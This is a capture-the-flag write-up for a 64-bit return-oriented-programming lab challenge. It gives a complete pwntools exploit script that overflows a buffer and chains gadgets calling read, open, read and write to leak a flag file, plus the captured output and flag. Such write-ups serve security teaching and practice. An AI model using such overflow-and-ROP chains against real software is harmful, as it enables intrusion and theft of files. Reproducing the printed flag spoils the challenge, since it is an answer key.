This is the 64 bit version of 3-rop-1
We just do exactly the same as what we have than previous one, notice here, the `read` in `input_func` accepts `0x180 = 384 bytes`. If we do direct p32 to p64 convention then our payload will be 392 bytes long, which is 8 bytes longer than what the original read consumes. write_addr is still hanging around in stdin when you rop into your read call, so that gets read in immediately.

To solve this problem, we can remove any of the pop null bytes in the call `open(bss, 0, 0);  // open file with name "flag"`. `Argv2` and `argv3` are null, we can omit one of the pop and write to make the payload fits in the `read` in `input_func`

So we have:
```
bss_addr = elf.bss()+100

open_addr = p.elf.symbols['open']
read_addr = p.elf.symbols['read']
write_addr = p.elf.symbols['write']
bss = p.elf.bss() + 100

pop_rdi = rop.rdi.address
pop_rsi_r15 = rop.rsi.address
pop_rdx = rop.rdx.address
pop_rsi = rop.rsi.address

payload = cyclic(0x88)

# read(0, bss, 4);  // read in "flag" from stdin and store it in the bss
payload += p64(pop_rdi)
payload += p64(0)
payload += p64(pop_rsi_r15)
payload += p64(bss)+p64(0)
payload += p64(pop_rdx)
payload += p64(5)
payload += p64(read_addr)

# open(bss, 0, 0);  // open file with name "flag"
payload += p64(pop_rdi)
payload += p64(bss)
payload += p64(pop_rsi_r15)
payload += p64(0)+p64(0)
# payload += p64(pop_rdx)
# payload += p64(0)
payload += p64(open_addr)

# read(3, bss, 100);  // read 100 bytes from it into the same bss address
payload += p64(pop_rdi)
payload += p64(3)
payload += p64(pop_rsi_r15)
payload += p64(bss)+p64(0)
payload += p64(pop_rdx)
payload += p64(100)
payload += p64(read_addr)

# write(1, bss, 100);  // write those same 100 bytes to stdout
payload += p64(pop_rdi)
payload += p64(1)
payload += p64(pop_rsi_r15)
payload += p64(bss)+p64(0)
payload += p64(pop_rdx)
payload += p64(100)
payload += p64(write_addr)

p.sendline(payload)
time.sleep(0.5)

p.sendline(b'flag\x00')
```
And we should be able to reveal the flag.

```Please type your name: 
Hello aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabC\x07!
cs6332{oPeN_r3AD_WriTE_eX1t}
\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00```